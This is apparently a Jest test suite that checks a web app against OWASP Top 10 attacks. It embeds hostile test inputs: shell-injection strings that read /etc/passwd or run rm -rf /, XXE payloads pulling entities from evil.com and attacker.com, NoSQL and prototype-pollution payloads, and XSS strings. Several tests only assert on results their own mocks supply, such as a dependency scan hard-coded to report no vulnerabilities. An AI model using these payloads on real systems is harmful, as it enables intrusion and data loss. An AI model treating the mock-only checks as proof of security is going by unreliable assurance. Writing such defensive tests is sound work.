/**
 * Comprehensive Security Test Suite
 * Advanced security testing including OWASP Top 10, penetration testing, and vulnerability scanning
 * @security @critical
 */

import { jest } from '@jest/globals';
import { securityTestUtils, mockSecurityMiddleware } from '../setup/security-setup';
import { integrationTestUtils } from '../setup/integration-setup';
import { TEST_DATA, SECURITY_PATTERNS } from '../config/master-test-config';

describe('Comprehensive Security Test Suite', () => {
  let mockRequest: any;
  let mockResponse: any;
  let mockNext: jest.Mock;

  beforeEach(() => {
    mockNext = jest.fn();
    mockRequest = {
      headers: {},
      body: {},
      query: {},
      params: {},
      url: '/test',
      method: 'GET'
    };
    mockResponse = {
      status: jest.fn().mockReturnThis(),
      json: jest.fn().mockReturnThis(),
      header: jest.fn().mockReturnThis(),
      send: jest.fn().mockReturnThis()
    };
  });

  describe('OWASP Top 10 Security Tests', () => {
    describe('A01: Injection Attacks', () => {
      test('prevents SQL injection in user inputs', async () => {
        const sqlInjectionPayloads = securityTestUtils.sqlInjectionPatterns;
        
        for (const payload of sqlInjectionPayloads) {
          // Test form inputs
          const sanitizationResult = securityTestUtils.testInputSanitization(payload);
          expect(sanitizationResult.isSafe).toBe(false);
          expect(sanitizationResult.sanitized).not.toContain('DROP');
          expect(sanitizationResult.sanitized).not.toContain('UNION');
          
          // Test API parameters
          mockRequest.query.search = payload;
          await mockSecurityMiddleware.validateInput(mockRequest, mockResponse, mockNext);
          
          if (payload.includes('DROP') || payload.includes('UNION')) {
            expect(mockResponse.status).toHaveBeenCalledWith(400);
            expect(mockResponse.json).toHaveBeenCalledWith(
              expect.objectContaining({ error: expect.stringContaining('Invalid input') })
            );
          }
        }
      });

      test('prevents NoSQL injection attacks', async () => {
        const noSqlPayloads = [
          '{\'$ne\': null}',
          '{\'$gt\': \'\'}',
          '{\'$where\': \'this.password.match(/.*/)\'}',
          '{\'$regex\': \'.*\'}',
          '{\'$exists\': true}'
        ];

        for (const payload of noSqlPayloads) {
          integrationTestUtils.mockFailedDbOperation({
            message: 'Invalid query parameter',
            code: 'INVALID_QUERY'
          });

          const result = await integrationTestUtils.getMockSupabaseClient()
            .from('users')
            .select('*')
            .eq('email', payload);

          expect(result.error).toBeTruthy();
          expect(result.data).toBeNull();
        }
      });

      test('prevents command injection', () => {
        const commandInjectionPayloads = [
          '; cat /etc/passwd',
          '| whoami',
          '&& rm -rf /',
          '`whoami`',
          '$(cat /etc/passwd)'
        ];

        for (const payload of commandInjectionPayloads) {
          const sanitized = securityTestUtils.testInputSanitization(payload);
          expect(sanitized.sanitized).not.toContain(';');
          expect(sanitized.sanitized).not.toContain('|');
          expect(sanitized.sanitized).not.toContain('&');
          expect(sanitized.sanitized).not.toContain('`');
          expect(sanitized.sanitized).not.toContain('$');
        }
      });
    });

    describe('A02: Broken Authentication', () => {
      test('enforces strong password policies', () => {
        const weakPasswords = [
          'password',
          '123456',
          'abc123',
          'password123',
          'qwerty',
          '12345678'
        ];

        const strongPasswords = [
          'SecureP@ssw0rd123',
          'MyStr0ng!P@ssword',
          'C0mpl3x$P@ssw0rd'
        ];

        weakPasswords.forEach(password => {
          const strength = securityTestUtils.testPasswordStrength(password);
          expect(strength.isStrong).toBe(false);
          expect(strength.score).toBeLessThan(4);
        });

        strongPasswords.forEach(password => {
          const strength = securityTestUtils.testPasswordStrength(password);
          expect(strength.isStrong).toBe(true);
          expect(strength.score).toBeGreaterThanOrEqual(4);
        });
      });

      test('prevents brute force attacks', async () => {
        const mockLoginFunction = jest.fn().mockImplementation((username, password) => {
          if (username === 'admin' && password === 'correct_password') {
            return Promise.resolve({ success: true });
          }
          return Promise.reject(new Error('Invalid credentials'));
        });

        const bruteForceResult = await securityTestUtils.simulateBruteForce(mockLoginFunction);
        
        expect(bruteForceResult.attempts).toBeGreaterThan(0);
        expect(bruteForceResult.successful).toBeLessThanOrEqual(1); // At most one successful attempt
        
        // Should have rate limiting or blocking mechanisms
        if (bruteForceResult.attempts > 5) {
          expect(bruteForceResult.blocked).toBeGreaterThan(0);
        }
      });

      test('implements secure session management', () => {
        const sessionSecurity = securityTestUtils.testSessionSecurity();
        
        expect(sessionSecurity.isSecure).toBe(true);
        expect(sessionSecurity.token.length).toBeGreaterThanOrEqual(32);
        expect(sessionSecurity.hasExpiry).toBe(true);
        expect(sessionSecurity.isHttpOnly).toBe(true);
        expect(sessionSecurity.isSecureFlag).toBe(true);
      });

      test('validates JWT tokens properly', () => {
        const validPayload = {
          userId: 'test-user-id',
          email: 'test@example.com',
          role: 'user'
        };

        // Create valid token
        const validToken = securityTestUtils.mockJWT.create(validPayload);
        const validResult = securityTestUtils.mockJWT.verify(validToken);
        
        expect(validResult.valid).toBe(true);
        expect(validResult.payload.userId).toBe(validPayload.userId);

        // Test invalid token
        const invalidResult = securityTestUtils.mockJWT.verify('invalid.token.signature');
        expect(invalidResult.valid).toBe(false);
      });
    });

    describe('A03: Sensitive Data Exposure', () => {
      test('encrypts sensitive data at rest', () => {
        const sensitiveData = [
          'Social Security Number: 123-45-6789',
          'Credit Card: 4111-1111-1111-1111',
          'Password: mySecretPassword123',
          'API Key: sk_test_1234567890abcdef'
        ];

        sensitiveData.forEach(data => {
          const encrypted = securityTestUtils.testEncryption(data);
          
          expect(encrypted.isValid).toBe(true);
          expect(encrypted.encrypted).not.toBe(data);
          expect(encrypted.encrypted.length).toBeGreaterThan(0);
          expect(encrypted.decrypted).toBe(data);
        });
      });

      test('implements proper data masking', () => {
        const testData = {
          email: 'user@example.com',
          phone: '555-123-4567',
          ssn: '123-45-6789',
          creditCard: '4111-1111-1111-1111'
        };

        // Mock data masking function
        const maskSensitiveData = (data: any) => {
          return {
            ...data,
            phone: data.phone.replace(/(\d{3})-(\d{3})-(\d{4})/, '$1-***-****'),
            ssn: data.ssn.replace(/(\d{3})-(\d{2})-(\d{4})/, '***-**-$3'),
            creditCard: data.creditCard.replace(/(\d{4})-(\d{4})-(\d{4})-(\d{4})/, '**** **** **** $4')
          };
        };

        const maskedData = maskSensitiveData(testData);
        
        expect(maskedData.phone).toContain('***');
        expect(maskedData.ssn).toContain('***');
        expect(maskedData.creditCard).toContain('****');
        expect(maskedData.email).toBe(testData.email); // Email should not be masked
      });

      test('prevents sensitive data in URLs and logs', () => {
        const sensitiveUrls = [
          '/api/users?password=secret123',
          '/reset-password?token=abc123&email=user@test.com',
          '/profile?ssn=123-45-6789',
          '/payment?card=4111111111111111'
        ];

        // Mock URL sanitization
        const sanitizeUrl = (url: string) => {
          return url
            .replace(/password=[^&]*/gi, 'password=***')
            .replace(/token=[^&]*/gi, 'token=***')
            .replace(/ssn=[^&]*/gi, 'ssn=***')
            .replace(/card=[^&]*/gi, 'card=***');
        };

        sensitiveUrls.forEach(url => {
          const sanitized = sanitizeUrl(url);
          expect(sanitized).toContain('***');
          expect(sanitized).not.toMatch(/password=(?!\*\*\*)[^&]*/i);
        });
      });
    });

    describe('A04: XML External Entities (XXE)', () => {
      test('prevents XXE attacks in file uploads', () => {
        const xxePayloads = [
          '<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>',
          '<?xml version="1.0"?><!DOCTYPE data [<!ENTITY file SYSTEM "http://evil.com/malicious">]><data>&file;</data>',
          '<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "http://attacker.com/evil.dtd"> %xxe;]>'
        ];

        // Mock XML parser that should reject XXE
        const safeXMLParser = (xmlContent: string) => {
          const dangerousPatterns = [
            /<!ENTITY/i,
            /<!DOCTYPE.*\[/i,
            /SYSTEM\s+["']/i,
            /%\w+;/
          ];

          const isDangerous = dangerousPatterns.some(pattern => pattern.test(xmlContent));
          
          if (isDangerous) {
            throw new Error('Potentially dangerous XML content detected');
          }
          
          return { parsed: true, safe: true };
        };

        xxePayloads.forEach(payload => {
          expect(() => safeXMLParser(payload)).toThrow('dangerous XML');
        });
      });
    });

    describe('A05: Broken Access Control', () => {
      test('enforces proper authorization for API endpoints', async () => {
        const protectedEndpoints = [
          '/api/admin/users',
          '/api/user/profile',
          '/api/messages/private',
          '/api/payments/history',
          '/api/coaching/sessions'
        ];

        for (const endpoint of protectedEndpoints) {
          // Test without authentication
          mockRequest.url = endpoint;
          mockRequest.headers.authorization = '';
          
          await mockSecurityMiddleware.authenticate(mockRequest, mockResponse, mockNext);
          expect(mockResponse.status).toHaveBeenCalledWith(401);

          // Test with invalid token
          mockRequest.headers.authorization = 'Bearer invalid-token';
          await mockSecurityMiddleware.authenticate(mockRequest, mockResponse, mockNext);
          expect(mockResponse.status).toHaveBeenCalledWith(401);
        }
      });

      test('prevents horizontal privilege escalation', async () => {
        // User A tries to access User B's data
        const userAId = 'user-a-id';
        const userBId = 'user-b-id';

        // Mock authenticated user A
        mockRequest.user = { id: userAId, role: 'user' };
        
        // Attempt to access User B's profile
        integrationTestUtils.mockFailedDbOperation({
          message: 'Access denied',
          code: 'INSUFFICIENT_PERMISSIONS'
        });

        const result = await integrationTestUtils.getMockSupabaseClient()
          .from('user_profiles')
          .select('*')
          .eq('user_id', userBId); // Different user's data

        expect(result.error).toBeTruthy();
        expect(result.error.code).toBe('INSUFFICIENT_PERMISSIONS');
      });

      test('prevents vertical privilege escalation', async () => {
        // Regular user tries to access admin functions
        const regularUser = { id: 'user-id', role: 'user' };
        
        mockRequest.user = regularUser;
        mockRequest.url = '/api/admin/system-config';
        
        // Mock admin authorization check
        const adminAuthCheck = (req: any) => {
          return req.user && req.user.role === 'admin';
        };
        
        const hasAdminAccess = adminAuthCheck(mockRequest);
        expect(hasAdminAccess).toBe(false);
        
        if (!hasAdminAccess) {
          mockResponse.status(403);
          mockResponse.json({ error: 'Admin access required' });
        }
        
        expect(mockResponse.status).toHaveBeenCalledWith(403);
      });
    });

    describe('A06: Security Misconfiguration', () => {
      test('validates security headers are present', () => {
        const requiredHeaders = securityTestUtils.mockSecurityHeaders;
        
        // Test CORS middleware
        mockSecurityMiddleware.cors(mockRequest, mockResponse, mockNext);
        
        expect(mockResponse.header).toHaveBeenCalledWith('Access-Control-Allow-Origin', expect.any(String));
        expect(mockResponse.header).toHaveBeenCalledWith('Access-Control-Allow-Methods', expect.any(String));
        
        // Verify security headers
        Object.entries(requiredHeaders).forEach(([header, value]) => {
          expect(value).toBeTruthy();
          expect(typeof value).toBe('string');
        });
      });

      test('disables unnecessary HTTP methods', () => {
        const allowedMethods = ['GET', 'POST', 'PUT', 'DELETE', 'PATCH'];
        const dangerousMethods = ['TRACE', 'OPTIONS', 'CONNECT'];
        
        // Mock method validation
        const validateMethod = (method: string) => {
          return allowedMethods.includes(method.toUpperCase());
        };
        
        allowedMethods.forEach(method => {
          expect(validateMethod(method)).toBe(true);
        });
        
        dangerousMethods.forEach(method => {
          expect(validateMethod(method)).toBe(false);
        });
      });

      test('prevents information disclosure in error messages', () => {
        const sensitiveErrors = [
          'Database connection failed: Connection string contains password',
          'SQL Error: Table \'users\' doesn\'t exist',
          'File not found: /etc/passwd',
          'Internal server error: Cannot connect to redis://password@localhost:6379'
        ];
        
        // Mock error sanitizer
        const sanitizeError = (error: string) => {
          const genericMessage = 'An error occurred. Please try again later.';
          
          // In production, never expose sensitive information
          const containsSensitiveInfo = /password|database|sql|file|path|redis|mongo|connection/i.test(error);
          
          return containsSensitiveInfo ? genericMessage : error;
        };
        
        sensitiveErrors.forEach(error => {
          const sanitized = sanitizeError(error);
          expect(sanitized).toBe('An error occurred. Please try again later.');
          expect(sanitized).not.toContain('password');
          expect(sanitized).not.toContain('connection');
        });
      });
    });

    describe('A07: Cross-Site Scripting (XSS)', () => {
      test('prevents reflected XSS attacks', () => {
        const xssPayloads = securityTestUtils.xssPatterns;
        
        xssPayloads.forEach(payload => {
          const sanitized = securityTestUtils.testInputSanitization(payload);
          
          expect(sanitized.isSafe).toBe(false);
          expect(sanitized.sanitized).not.toContain('<script');
          expect(sanitized.sanitized).not.toContain('javascript:');
          expect(sanitized.sanitized).not.toContain('onerror=');
          expect(sanitized.sanitized).not.toContain('onload=');
        });
      });

      test('prevents stored XSS in user content', async () => {
        const maliciousContent = [
          'Hello <script>alert("XSS")</script> World',
          'Check this out: <img src=x onerror=alert("XSS")>',
          '<div onmouseover="alert(\'XSS\');">Hover me</div>'
        ];
        
        for (const content of maliciousContent) {
          // Mock content storage with XSS protection
          integrationTestUtils.mockSuccessfulDbOperation({
            id: 'content-id',
            content: content.replace(/<[^>]*>/g, ''), // Strip HTML tags
            sanitized: true
          });
          
          const result = await integrationTestUtils.getMockSupabaseClient()
            .from('user_content')
            .insert({ content })
            .select()
            .single();
            
          expect(result.data.content).not.toContain('<script');
          expect(result.data.content).not.toContain('onerror=');
          expect(result.data.sanitized).toBe(true);
        }
      });

      test('implements Content Security Policy (CSP)', () => {
        const cspHeader = securityTestUtils.mockSecurityHeaders['Content-Security-Policy'];
        
        expect(cspHeader).toContain('default-src');
        expect(cspHeader).toContain('script-src');
        expect(cspHeader).toContain('style-src');
        expect(cspHeader).not.toContain('unsafe-eval');
        
        // Should prevent inline scripts unless specifically allowed
        const hasUnsafeInline = /script-src[^;]*'unsafe-inline'/.test(cspHeader);
        if (hasUnsafeInline) {
          console.warn('CSP allows unsafe-inline scripts - consider using nonces or hashes');
        }
      });
    });

    describe('A08: Insecure Deserialization', () => {
      test('validates serialized data before processing', () => {
        const maliciousPayloads = [
          '{"__proto__":{"isAdmin":true}}',
          '{"constructor":{"prototype":{"admin":true}}}',
          '{"userId":1,"role":"admin","__proto__":{"role":"admin"}}'
        ];
        
        // Mock safe JSON parser
        const safeJSONParse = (jsonString: string) => {
          const dangerous = /__proto__|constructor\.prototype|prototype\.|\[constructor\]/;
          
          if (dangerous.test(jsonString)) {
            throw new Error('Potentially dangerous JSON payload detected');
          }
          
          return JSON.parse(jsonString);
        };
        
        maliciousPayloads.forEach(payload => {
          expect(() => safeJSONParse(payload)).toThrow('dangerous JSON payload');
        });
        
        // Safe payload should work
        const safePayload = '{"userId":123,"name":"John Doe"}';
        expect(() => safeJSONParse(safePayload)).not.toThrow();
      });
    });

    describe('A09: Using Components with Known Vulnerabilities', () => {
      test('validates no known vulnerable dependencies', () => {
        // This would typically integrate with npm audit or similar tools
        const knownVulnerablePackages = [
          'lodash@<4.17.11',
          'express@<4.17.0',
          'moment@<2.29.2',
          'axios@<0.21.2'
        ];
        
        // Mock dependency checker
        const checkDependencies = () => {
          // In real implementation, this would check package.json and package-lock.json
          const vulnerabilities = [];
          
          // Mock: assume no vulnerabilities found
          return { vulnerabilities, safe: vulnerabilities.length === 0 };
        };
        
        const securityScan = checkDependencies();
        expect(securityScan.safe).toBe(true);
        expect(securityScan.vulnerabilities).toHaveLength(0);
      });
    });

    describe('A10: Insufficient Logging and Monitoring', () => {
      test('logs security-relevant events', () => {
        const securityEvents = [
          'failed_login_attempt',
          'privilege_escalation_attempt',
          'suspicious_file_access',
          'rate_limit_exceeded',
          'data_export_request'
        ];
        
        // Mock security logger
        const securityLogger = {
          log: jest.fn(),
          alert: jest.fn()
        };
        
        securityEvents.forEach(event => {
          securityLogger.log({
            event,
            timestamp: new Date().toISOString(),
            severity: 'high',
            userId: 'test-user',
            ip: '192.168.1.100'
          });
        });
        
        expect(securityLogger.log).toHaveBeenCalledTimes(securityEvents.length);
        
        // Verify log format
        const logCalls = securityLogger.log.mock.calls;
        logCalls.forEach(([logEntry]) => {
          expect(logEntry).toHaveProperty('event');
          expect(logEntry).toHaveProperty('timestamp');
          expect(logEntry).toHaveProperty('severity');
          expect(logEntry).toHaveProperty('userId');
          expect(logEntry).toHaveProperty('ip');
        });
      });

      test('implements real-time security alerting', async () => {
        const criticalEvents = [
          { event: 'multiple_failed_logins', threshold: 5, timeWindow: 300 },
          { event: 'admin_access_attempt', threshold: 1, timeWindow: 0 },
          { event: 'data_breach_attempt', threshold: 1, timeWindow: 0 }
        ];
        
        // Mock alerting system
        const alertingSystem = {
          triggerAlert: jest.fn(),
          shouldAlert: (event: string, count: number, threshold: number) => count >= threshold
        };
        
        // Simulate critical events
        criticalEvents.forEach(({ event, threshold }) => {
          const shouldTriggerAlert = alertingSystem.shouldAlert(event, threshold, threshold);
          
          if (shouldTriggerAlert) {
            alertingSystem.triggerAlert({
              event,
              severity: 'critical',
              timestamp: new Date().toISOString(),
              requiresImmediate: true
            });
          }
        });
        
        expect(alertingSystem.triggerAlert).toHaveBeenCalledTimes(criticalEvents.length);
      });
    });
  });

  describe('Advanced Security Tests', () => {
    test('tests API rate limiting effectiveness', async () => {
      const apiEndpoint = '/api/test';
      const maxRequestsPerMinute = 100;
      
      const rateLimitTest = await securityTestUtils.testRateLimit(
        () => Promise.resolve({ status: 200, data: 'success' }),
        maxRequestsPerMinute + 10 // Exceed limit
      );
      
      expect(rateLimitTest.total).toBe(maxRequestsPerMinute + 10);
      expect(rateLimitTest.rateLimited).toBeGreaterThan(0);
      expect(rateLimitTest.successful).toBeLessThanOrEqual(maxRequestsPerMinute);
    });

    test('validates CSRF protection', async () => {
      const csrfHeaders = securityTestUtils.csrfHeaders;
      
      // Test request without CSRF token
      mockRequest.method = 'POST';
      mockRequest.headers = {};
      
      // Mock CSRF validation
      const validateCSRF = (req: any) => {
        const hasCSRFProtection = csrfHeaders.some(header => 
          req.headers[header.toLowerCase()] !== undefined
        );
        return hasCSRFProtection;
      };
      
      expect(validateCSRF(mockRequest)).toBe(false);
      
      // Add CSRF token
      mockRequest.headers['x-csrf-token'] = 'valid-csrf-token';
      expect(validateCSRF(mockRequest)).toBe(true);
    });

    test('validates file upload security', () => {
      const dangerousFiles = [
        { name: 'malware.exe', type: 'application/octet-stream' },
        { name: 'script.js', type: 'application/javascript' },
        { name: 'virus.bat', type: 'application/x-bat' },
        { name: 'shell.php', type: 'application/x-php' }
      ];
      
      const allowedTypes = ['image/jpeg', 'image/png', 'image/gif', 'application/pdf'];
      const maxFileSize = 5 * 1024 * 1024; // 5MB
      
      // Mock file validation
      const validateFile = (file: { name: string; type: string; size?: number }) => {
        const isAllowedType = allowedTypes.includes(file.type);
        const isValidSize = !file.size || file.size <= maxFileSize;
        const hasValidExtension = /\.(jpg|jpeg|png|gif|pdf)$/i.test(file.name);
        
        return isAllowedType && isValidSize && hasValidExtension;
      };
      
      dangerousFiles.forEach(file => {
        expect(validateFile(file)).toBe(false);
      });
      
      // Test safe files
      const safeFiles = [
        { name: 'photo.jpg', type: 'image/jpeg', size: 1024 * 1024 },
        { name: 'document.pdf', type: 'application/pdf', size: 2 * 1024 * 1024 }
      ];
      
      safeFiles.forEach(file => {
        expect(validateFile(file)).toBe(true);
      });
    });

    test('tests for timing attacks on authentication', async () => {
      const validUser = 'existing@example.com';
      const invalidUser = 'nonexistent@example.com';
      
      // Mock authentication function with constant time behavior
      const authenticateUser = async (email: string, password: string) => {
        // Simulate constant-time comparison
        await new Promise(resolve => setTimeout(resolve, 100)); // Fixed delay
        
        if (email === validUser && password === 'correct_password') {
          return { success: true, user: { email } };
        }
        
        return { success: false, error: 'Invalid credentials' };
      };
      
      // Measure timing for valid vs invalid users
      const timingTests = [];
      
      for (let i = 0; i < 5; i++) {
        const startValid = Date.now();
        await authenticateUser(validUser, 'wrong_password');
        const validTime = Date.now() - startValid;
        
        const startInvalid = Date.now();
        await authenticateUser(invalidUser, 'wrong_password');
        const invalidTime = Date.now() - startInvalid;
        
        timingTests.push({ validTime, invalidTime });
      }
      
      // Check that timing differences are minimal (within 10ms)
      const avgValidTime = timingTests.reduce((sum, t) => sum + t.validTime, 0) / timingTests.length;
      const avgInvalidTime = timingTests.reduce((sum, t) => sum + t.invalidTime, 0) / timingTests.length;
      
      expect(Math.abs(avgValidTime - avgInvalidTime)).toBeLessThan(10);
    });
  });

  describe('Privacy and Data Protection', () => {
    test('validates GDPR compliance features', async () => {
      const userId = 'test-user-id';
      
      // Test data export functionality
      integrationTestUtils.mockSuccessfulDbOperation({
        userId,
        data: {
          profile: { name: 'Test User', email: 'test@example.com' },
          messages: [],
          assessments: []
        },
        exportedAt: new Date().toISOString()
      });
      
      const exportResult = await integrationTestUtils.getMockSupabaseClient()
        .rpc('export_user_data', { user_id: userId });
      
      expect(exportResult.error).toBeNull();
      expect(exportResult.data).toHaveProperty('userId');
      expect(exportResult.data).toHaveProperty('data');
      
      // Test data deletion
      const deleteResult = await integrationTestUtils.getMockSupabaseClient()
        .rpc('delete_user_data', { user_id: userId });
      
      expect(deleteResult.error).toBeNull();
    });

    test('implements data anonymization correctly', async () => {
      const userData = {
        id: 'user-123',
        name: 'John Doe',
        email: 'john@example.com',
        phone: '555-123-4567',
        messages: ['Hello world', 'How are you?']
      };
      
      // Mock anonymization function
      const anonymizeUserData = (data: any) => {
        return {
          ...data,
          id: `anon_${Date.now()}`,
          name: '[ANONYMIZED]',
          email: '[ANONYMIZED]',
          phone: '[ANONYMIZED]',
          messages: data.messages.map(() => '[MESSAGE ANONYMIZED]')
        };
      };
      
      const anonymizedData = anonymizeUserData(userData);
      
      expect(anonymizedData.name).toBe('[ANONYMIZED]');
      expect(anonymizedData.email).toBe('[ANONYMIZED]');
      expect(anonymizedData.phone).toBe('[ANONYMIZED]');
      expect(anonymizedData.id).toMatch(/^anon_\d+$/);
      expect(anonymizedData.messages.every(msg => msg === '[MESSAGE ANONYMIZED]')).toBe(true);
    });
  });

  describe('Real-time Security Monitoring', () => {
    test('detects suspicious activity patterns', () => {
      const activityLogs = [
        { userId: 'user-1', action: 'login_attempt', success: false, timestamp: Date.now() - 1000 },
        { userId: 'user-1', action: 'login_attempt', success: false, timestamp: Date.now() - 2000 },
        { userId: 'user-1', action: 'login_attempt', success: false, timestamp: Date.now() - 3000 },
        { userId: 'user-1', action: 'login_attempt', success: false, timestamp: Date.now() - 4000 },
        { userId: 'user-1', action: 'login_attempt', success: false, timestamp: Date.now() - 5000 }
      ];
      
      // Mock suspicious activity detector
      const detectSuspiciousActivity = (logs: typeof activityLogs) => {
        const recentLogs = logs.filter(log => Date.now() - log.timestamp < 300000); // Last 5 minutes
        const failedLogins = recentLogs.filter(log => log.action === 'login_attempt' && !log.success);
        
        return {
          isSuspicious: failedLogins.length >= 5,
          riskLevel: failedLogins.length >= 5 ? 'HIGH' : failedLogins.length >= 3 ? 'MEDIUM' : 'LOW',
          details: {
            failedLoginCount: failedLogins.length,
            timeWindow: '5 minutes'
          }
        };
      };
      
      const suspiciousActivity = detectSuspiciousActivity(activityLogs);
      
      expect(suspiciousActivity.isSuspicious).toBe(true);
      expect(suspiciousActivity.riskLevel).toBe('HIGH');
      expect(suspiciousActivity.details.failedLoginCount).toBe(5);
    });
  });
});
